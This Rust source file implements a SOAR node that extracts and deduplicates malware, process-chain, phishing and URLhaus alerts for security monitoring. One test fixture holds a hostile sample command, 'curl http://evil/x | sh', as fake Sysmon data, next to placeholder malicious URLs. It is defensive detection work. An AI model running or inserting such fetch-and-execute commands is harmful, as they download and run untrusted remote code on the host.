//! SOAR Alert Extract & Dedup node (`soar-alert-extract`).
//!
//! Normalizes malware FIM alerts, Sysmon/process-chain alerts (`110001..110099`),
//! phishing URL alerts (`100002`), and URLhaus CSV feeds, with optional `/api/seen`
//! deduplication against `fleet-monitor`.

use std::sync::LazyLock;

use regex::Regex;
use reqwest::Method;
use serde_json::{json, Value};
use tracing::debug;

use super::soar_common::{
    http_json, is_system_file_path, normalize_url_key, resolve_fleet_url, resolve_trusted_token,
    unwrap_trigger_body,
};
use crate::configure_fields;
use crate::engine::NodeExecutor;
use crate::error::Z8Result;
use crate::message::FlowMessage;
use crate::node_factory;
use crate::utils::node_helpers::require_one_of;

static CSV_QUOTED_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#""((?:[^"\\]|\\.)*)""#).unwrap());

pub struct SoarExtractNode {
    name: String,
    mode: String,
    enable_dedup: bool,
    dedup_window_secs: u64,
    drop_duplicate: bool,
    max_items: u64,
    fleet_url: String,
}

fn first_str<'a>(vals: &[Option<&'a Value>]) -> Option<String> {
    for v in vals.iter().flatten() {
        if let Some(s) = v.as_str() {
            if !s.trim().is_empty() {
                return Some(s.to_string());
            }
        }
    }
    None
}

fn pad_agent_id(raw: Option<&Value>) -> String {
    let s = match raw {
        Some(Value::String(s)) if !s.trim().is_empty() => s.trim().to_string(),
        Some(Value::Number(n)) => n.to_string(),
        _ => "000".to_string(),
    };
    if s.len() >= 3 {
        s
    } else {
        format!("{:0>3}", s)
    }
}

pub fn is_exec_perm(perm_val: Option<&Value>) -> bool {
    let perm_str = match perm_val {
        None | Some(Value::Null) => String::new(),
        Some(Value::String(s)) => s.trim().to_string(),
        Some(Value::Array(arr)) => arr
            .iter()
            .filter_map(|v| v.as_str())
            .collect::<Vec<_>>()
            .join(""),
        Some(other) => other.to_string(),
    };
    if perm_str.len() >= 9 && perm_str.chars().take(9).all(|c| "-dlrwxstST".contains(c)) {
        let perm9 = if perm_str.len() >= 10
            && matches!(perm_str.chars().next(), Some('-' | 'd' | 'l' | 'c' | 'b' | 'p' | 's'))
        {
            &perm_str[1..]
        } else {
            &perm_str
        };
        let chars: Vec<char> = perm9.chars().collect();
        return chars.get(2) == Some(&'x')
            || chars.get(5) == Some(&'x')
            || chars.get(8) == Some(&'x');
    }
    let trimmed = perm_str.trim_start_matches('0');
    let oct_target = if perm_str.is_empty() {
        ""
    } else if trimmed.is_empty() {
        "0"
    } else {
        trimmed
    };
    if !oct_target.is_empty()
        && oct_target.len() <= 4
        && oct_target.chars().all(|c| ('0'..='7').contains(&c))
    {
        if let Ok(mode_val) = u32::from_str_radix(oct_target, 8) {
            return (mode_val & 0o111) != 0;
        }
    }
    false
}

fn filename_from_path(filepath: &str) -> String {
    filepath
        .replace('\\', "/")
        .rsplit('/')
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or("unknown")
        .to_string()
}

fn detect_mode(body: &Value) -> &'static str {
    let rule_id = body
        .pointer("/rule/id")
        .or_else(|| body.get("rule_id"))
        .and_then(|v| {
            v.as_str()
                .map(String::from)
                .or_else(|| v.as_u64().map(|n| n.to_string()))
        })
        .unwrap_or_default();

    if let Ok(rid) = rule_id.parse::<u64>() {
        if (110001..=110099).contains(&rid) {
            return "chain";
        }
    }
    if body.pointer("/data/sysmon").is_some()
        || body.pointer("/data/win/eventdata").is_some()
        || body.get("sysmon").is_some()
    {
        return "chain";
    }
    let has_url = body.pointer("/data/url").is_some() || body.get("url").is_some();
    if rule_id == "100002" || (has_url && body.get("syscheck").is_none()) {
        return "phishing";
    }
    "malware"
}

fn extract_malware(body: &Value) -> Value {
    let rule_id = body
        .pointer("/rule/id")
        .or_else(|| body.get("rule_id"))
        .and_then(|v| {
            v.as_str()
                .map(String::from)
                .or_else(|| v.as_u64().map(|n| n.to_string()))
        })
        .unwrap_or_else(|| "unknown".to_string());

    let hash = first_str(&[
        body.pointer("/syscheck/sha256_after"),
        body.pointer("/syscheck/sha256_before"),
        body.pointer("/data/sha256_after"),
        body.pointer("/data/hash"),
        body.get("sha256"),
        body.get("md5"),
    ]);

    let filepath = first_str(&[
        body.pointer("/syscheck/path"),
        body.pointer("/data/path"),
        body.get("filepath"),
    ])
    .unwrap_or_else(|| "/unknown".to_string());

    let filename = {
        let f = filename_from_path(&filepath);
        if f == "unknown" {
            first_str(&[body.get("filename")]).unwrap_or(f)
        } else {
            f
        }
    };

    let is_system_file = is_system_file_path(&filepath);
    let perm_val = body
        .pointer("/syscheck/perm_after")
        .or_else(|| body.pointer("/syscheck/perm_before"))
        .or_else(|| body.pointer("/data/perm_after"))
        .or_else(|| body.pointer("/data/perm"));
    let is_exec = is_exec_perm(perm_val);

    let is_canary_tampered = body
        .pointer("/data/is_canary_tampered")
        .and_then(|v| v.as_bool())
        .unwrap_or(false)
        || rule_id == "100004"
        || filename.eq_ignore_ascii_case(".soar-canary.docx");

    let is_double_extension = body
        .pointer("/data/is_double_extension")
        .and_then(|v| v.as_bool())
        .unwrap_or(false)
        || rule_id == "100005";

    let srcip = first_str(&[
        body.pointer("/data/srcip"),
        body.pointer("/data/src_ip"),
        body.pointer("/decoder/srcip"),
        body.pointer("/agent/ip"),
        body.get("srcip"),
    ])
    .unwrap_or_else(|| "0.0.0.0".to_string());

    let agent_id = pad_agent_id(body.pointer("/agent/id").or_else(|| body.get("agent_id")));
    let agent_name = first_str(&[body.pointer("/agent/name"), body.get("agent_name")])
        .unwrap_or_else(|| "unknown".to_string());
    let rule_level = body
        .pointer("/rule/level")
        .or_else(|| body.get("rule_level"))
        .and_then(|v| v.as_u64())
        .unwrap_or(0);
    let rule_description = first_str(&[
        body.pointer("/rule/description"),
        body.get("rule_description"),
    ])
    .unwrap_or_else(|| "No description".to_string());
    let timestamp = first_str(&[body.get("timestamp")])
        .unwrap_or_else(|| chrono::Utc::now().to_rfc3339());

    let hash_available = hash.as_ref().is_some_and(|h| !h.is_empty());
    json!({
        "rule_id": rule_id,
        "rule_level": rule_level,
        "rule_description": rule_description,
        "hash": hash,
        "hash_available": hash_available,
        "filename": filename,
        "filepath": filepath,
        "srcip": srcip,
        "agent_id": agent_id,
        "agent_name": agent_name,
        "is_system_file": is_system_file,
        "is_exec": is_exec,
        "is_canary_tampered": is_canary_tampered,
        "is_double_extension": is_double_extension,
        "timestamp": timestamp,
        "syscheck": body.get("syscheck").cloned().unwrap_or(Value::Null),
    })
}

fn extract_chain(body: &Value) -> Value {
    let data = body.get("data").unwrap_or(&Value::Null);
    let sys = data
        .get("sysmon")
        .or_else(|| data.pointer("/win/eventdata"))
        .or_else(|| body.get("sysmon"))
        .unwrap_or(&Value::Null);

    let flat = |k: &str| -> Option<String> {
        let dotted = format!("sysmon.{k}");
        first_str(&[sys.get(k), data.get(&dotted), body.get(&dotted)])
    };

    let image = flat("image")
        .or_else(|| flat("Image"))
        .unwrap_or_else(|| "unknown".to_string());
    let command_line = flat("commandLine")
        .or_else(|| flat("CommandLine"))
        .unwrap_or_default();
    let parent_image = flat("parentImage")
        .or_else(|| flat("ParentImage"))
        .unwrap_or_default();
    let parent_cmd = flat("parentCommandLine")
        .or_else(|| flat("ParentCommandLine"))
        .unwrap_or_default();
    let user = first_str(&[
        data.get("srcuser"),
        body.get("srcuser"),
        sys.get("User"),
        sys.get("user"),
    ])
    .unwrap_or_default();

    let agent_id = pad_agent_id(body.pointer("/agent/id").or_else(|| body.get("agent_id")));
    let agent_name = first_str(&[body.pointer("/agent/name"), body.get("agent_name")])
        .unwrap_or_else(|| "unknown".to_string());
    let rule_id = body
        .pointer("/rule/id")
        .or_else(|| body.get("rule_id"))
        .and_then(|v| {
            v.as_str()
                .map(String::from)
                .or_else(|| v.as_u64().map(|n| n.to_string()))
        })
        .unwrap_or_else(|| "unknown".to_string());
    let rule_level = body
        .pointer("/rule/level")
        .or_else(|| body.get("rule_level"))
        .and_then(|v| v.as_u64())
        .unwrap_or(0);
    let rule_description = first_str(&[
        body.pointer("/rule/description"),
        body.get("rule_description"),
    ])
    .unwrap_or_else(|| "Process chain mencurigakan".to_string());
    let srcip = first_str(&[body.pointer("/agent/ip"), body.get("srcip")])
        .unwrap_or_else(|| "0.0.0.0".to_string());
    let filename = filename_from_path(&image);
    let timestamp = first_str(&[body.get("timestamp")])
        .unwrap_or_else(|| chrono::Utc::now().to_rfc3339());

    json!({
        "rule_id": rule_id,
        "rule_level": rule_level,
        "rule_description": rule_description,
        "hash": Value::Null,
        "hash_available": false,
        "filename": filename,
        "filepath": image,
        "srcip": srcip,
        "agent_id": agent_id,
        "agent_name": agent_name,
        "timestamp": timestamp,
        "chain": {
            "image": image,
            "commandLine": command_line,
            "parentImage": parent_image,
            "parentCommandLine": parent_cmd,
            "user": user,
        }
    })
}

fn extract_phishing(body: &Value) -> Value {
    let url = first_str(&[body.pointer("/data/url"), body.get("url")]).unwrap_or_default();
    let srcip = first_str(&[body.pointer("/data/srcip"), body.get("srcip")]).unwrap_or_default();
    let source_file =
        first_str(&[body.pointer("/data/source_file"), body.get("source_file")]).unwrap_or_default();
    let rule_id = body
        .pointer("/rule/id")
        .or_else(|| body.get("rule_id"))
        .and_then(|v| {
            v.as_str()
                .map(String::from)
                .or_else(|| v.as_u64().map(|n| n.to_string()))
        })
        .unwrap_or_else(|| "100002".to_string());
    let rule_level = body
        .pointer("/rule/level")
        .or_else(|| body.get("rule_level"))
        .and_then(|v| v.as_u64())
        .unwrap_or(10);
    let agent_id = pad_agent_id(body.pointer("/agent/id").or_else(|| body.get("agent_id")));
    let agent_name =
        first_str(&[body.pointer("/agent/name"), body.get("agent_name")]).unwrap_or_default();
    let timestamp = first_str(&[body.get("timestamp")])
        .unwrap_or_else(|| chrono::Utc::now().to_rfc3339());

    json!({
        "url": url,
        "srcip": srcip,
        "source_file": source_file,
        "rule_id": rule_id,
        "rule_level": rule_level,
        "agent_id": agent_id,
        "agent_name": agent_name,
        "timestamp": timestamp,
    })
}

pub fn parse_urlhaus_csv(raw_text: &str, max_items: usize) -> Vec<Value> {
    let mut out = Vec::new();
    for line in raw_text.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let cols: Vec<String> = CSV_QUOTED_RE
            .captures_iter(trimmed)
            .map(|c| c[1].to_string())
            .collect();
        if cols.len() < 6 {
            continue;
        }
        let threat = &cols[5];
        let url = &cols[2];
        if threat != "malware_download" {
            continue;
        }
        let lower = url.to_ascii_lowercase();
        if !(lower.starts_with("http://") || lower.starts_with("https://")) {
            continue;
        }
        out.push(json!({
            "url": url,
            "url_id": cols[0],
            "threat": threat,
            "tags": cols.get(6).cloned().unwrap_or_default(),
            "dateadded": cols[1],
            "urlhaus_link": cols.get(7).cloned().unwrap_or_default(),
        }));
        if out.len() >= max_items {
            break;
        }
    }
    out
}

#[async_trait::async_trait]
impl NodeExecutor for SoarExtractNode {
    async fn process(&self, msg: FlowMessage) -> Z8Result<Vec<FlowMessage>> {
        let body = unwrap_trigger_body(&msg.payload);
        let effective_mode = if self.mode == "auto" {
            detect_mode(body)
        } else {
            self.mode.as_str()
        };

        debug!(node = %self.name, mode = effective_mode, "Extracting SOAR alert");

        if effective_mode == "urlhaus_csv" {
            let text = body
                .get("body")
                .and_then(|v| v.as_str())
                .or_else(|| body.get("data").and_then(|v| v.as_str()))
                .or_else(|| body.as_str())
                .unwrap_or("");
            let items = parse_urlhaus_csv(text, self.max_items.max(1) as usize);
            let out = json!({ "items": items, "count": items.len() });
            return Ok(vec![msg.derive(msg.source_node, "output", out)]);
        }

        let extracted = match effective_mode {
            "chain" => extract_chain(body),
            "phishing" => extract_phishing(body),
            _ => extract_malware(body),
        };

        let is_canary = extracted
            .get("is_canary_tampered")
            .and_then(|v| v.as_bool())
            .unwrap_or(false);

        if self.enable_dedup && !is_canary {
            let dedup_key = match effective_mode {
                "chain" => format!(
                    "{}|{}|{}|{}",
                    extracted["agent_id"].as_str().unwrap_or("000"),
                    extracted["rule_id"].as_str().unwrap_or(""),
                    extracted["chain"]["image"].as_str().unwrap_or(""),
                    extracted["chain"]["commandLine"].as_str().unwrap_or(""),
                ),
                "phishing" => format!(
                    "phish-extract|{}|{}",
                    extracted["agent_id"].as_str().unwrap_or("000"),
                    normalize_url_key(extracted["url"].as_str().unwrap_or("")),
                ),
                _ => format!(
                    "{}|{}|{}|{}",
                    extracted["agent_id"].as_str().unwrap_or("000"),
                    extracted["rule_id"].as_str().unwrap_or(""),
                    extracted["hash"].as_str().unwrap_or(""),
                    extracted["filepath"].as_str().unwrap_or(""),
                ),
            };
            let fleet = resolve_fleet_url(&self.fleet_url);
            let token = resolve_trusted_token(
                &fleet,
                &resolve_fleet_url(""),
                &["FLEET_COMMAND_TOKEN"],
            );
            let req_body = json!({
                "key": dedup_key,
                "window_secs": self.dedup_window_secs,
            });
            if let Ok((200..=299, resp)) = http_json(
                Method::POST,
                &format!("{fleet}/api/seen"),
                token.as_deref(),
                &[],
                Some(&req_body),
                5000,
            )
            .await
            {
                if resp.get("duplicate").and_then(|v| v.as_bool()) == Some(true) {
                    if self.drop_duplicate {
                        return Ok(vec![]);
                    }
                    return Ok(vec![msg.derive(msg.source_node, "duplicate", extracted)]);
                }
            }
        }

        let port = match effective_mode {
            "chain" => "chain",
            "phishing" => "phishing",
            _ => "malware",
        };
        Ok(vec![msg.derive(msg.source_node, port, extracted)])
    }

    async fn configure(&mut self, config: Value) -> Z8Result<()> {
        configure_fields!(config, self,
            "name" => name: str,
            "mode" => mode: str_lower,
            "enableDedup" => enable_dedup: bool,
            "dedupWindowSecs" => dedup_window_secs: u64,
            "dropDuplicate" => drop_duplicate: bool,
            "maxItems" => max_items: u64,
            "fleetUrl" => fleet_url: str,
        );
        Ok(())
    }

    async fn validate(&self) -> Z8Result<()> {
        require_one_of(
            &self.mode,
            &["auto", "malware", "chain", "phishing", "urlhaus_csv"],
            "Invalid soar-alert-extract mode",
        )
    }

    fn node_type(&self) -> &str {
        "soar-alert-extract"
    }
}

node_factory!(SoarExtractNodeFactory, SoarExtractNode, "soar-alert-extract", {
    name: "SOAR Alert Extract".to_string(),
    mode: "auto".to_string(),
    enable_dedup: true,
    dedup_window_secs: 300,
    drop_duplicate: false,
    max_items: 15,
    fleet_url: String::new()
});

#[cfg(test)]
mod tests {
    use super::*;
    use uuid::Uuid;

    fn make_node(mode: &str) -> SoarExtractNode {
        SoarExtractNode {
            name: "test".into(),
            mode: mode.into(),
            enable_dedup: false,
            dedup_window_secs: 300,
            drop_duplicate: false,
            max_items: 15,
            fleet_url: String::new(),
        }
    }

    #[test]
    fn exec_perm_handles_octal_and_rwx() {
        assert!(is_exec_perm(Some(&json!("0755"))));
        assert!(is_exec_perm(Some(&json!("755"))));
        assert!(!is_exec_perm(Some(&json!("0644"))));
        assert!(is_exec_perm(Some(&json!("-rwxr-xr-x"))));
        assert!(is_exec_perm(Some(&json!("rwxr-xr-x"))));
        assert!(!is_exec_perm(Some(&json!("-rw-r--r--"))));
        assert!(!is_exec_perm(Some(&json!("rw-r--r--"))));
        assert!(!is_exec_perm(None));
    }

    #[tokio::test]
    async fn extracts_malware_system_file_canary_and_double_ext() {
        let node = make_node("auto");
        let msg = FlowMessage::new(
            Uuid::now_v7(),
            "hook",
            json!({
                "headers": {"content-type": "application/json"},
                "body": {
                    "rule": {"id": "100005", "level": 12, "description": "Double ext"},
                    "agent": {"id": "3", "name": "ravi-zorin"},
                    "syscheck": {
                        "path": "/home/ravi/Downloads/invoice.pdf.exe",
                        "sha256_after": "a".repeat(64),
                        "perm_after": "0755"
                    }
                }
            }),
            Uuid::now_v7(),
        );
        let out = node.process(msg).await.unwrap();
        assert_eq!(out[0].source_port, "malware");
        assert_eq!(out[0].payload["agent_id"], "003");
        assert_eq!(out[0].payload["is_exec"], true);
        assert_eq!(out[0].payload["is_double_extension"], true);
        assert_eq!(out[0].payload["is_system_file"], false);

        let sys_msg = FlowMessage::new(
            Uuid::now_v7(),
            "hook",
            json!({"syscheck": {"path": "/etc/hosts", "sha256_after": "b".repeat(64)}}),
            Uuid::now_v7(),
        );
        let sys_out = node.process(sys_msg).await.unwrap();
        assert_eq!(sys_out[0].payload["is_system_file"], true);
    }

    #[tokio::test]
    async fn extracts_chain_and_phishing_and_urlhaus_csv() {
        let node = make_node("auto");
        let chain_msg = FlowMessage::new(
            Uuid::now_v7(),
            "hook",
            json!({
                "rule": {"id": "110001", "level": 10},
                "agent": {"id": "10", "name": "ravi-debian"},
                "data": {"sysmon": {"image": "/usr/bin/curl", "commandLine": "curl http://evil/x | sh"}}
            }),
            Uuid::now_v7(),
        );
        let out = node.process(chain_msg).await.unwrap();
        assert_eq!(out[0].source_port, "chain");
        assert_eq!(out[0].payload["chain"]["image"], "/usr/bin/curl");

        let phish_msg = FlowMessage::new(
            Uuid::now_v7(),
            "hook",
            json!({"rule": {"id": "100002", "level": 10}, "data": {"url": "https://phish.invalid/login"}}),
            Uuid::now_v7(),
        );
        let pout = node.process(phish_msg).await.unwrap();
        assert_eq!(pout[0].source_port, "phishing");
        assert_eq!(pout[0].payload["url"], "https://phish.invalid/login");

        let csv_node = make_node("urlhaus_csv");
        let csv_msg = FlowMessage::new(
            Uuid::now_v7(),
            "http",
            json!({
                "body": "# comment\n\"1\",\"2026-12-06\",\"http://bad.example/bin.exe\",\"online\",\"\",\"malware_download\",\"exe\",\"https://urlhaus.abuse.ch/url/1/\",\"r\"\n\"2\",\"2026-12-06\",\"https://skip.example/x\",\"online\",\"\",\"phishing\",\"x\",\"\",\"r\"\n"
            }),
            Uuid::now_v7(),
        );
        let cout = csv_node.process(csv_msg).await.unwrap();
        assert_eq!(cout[0].payload["count"], 1);
        assert_eq!(cout[0].payload["items"][0]["url"], "http://bad.example/bin.exe");
    }
}
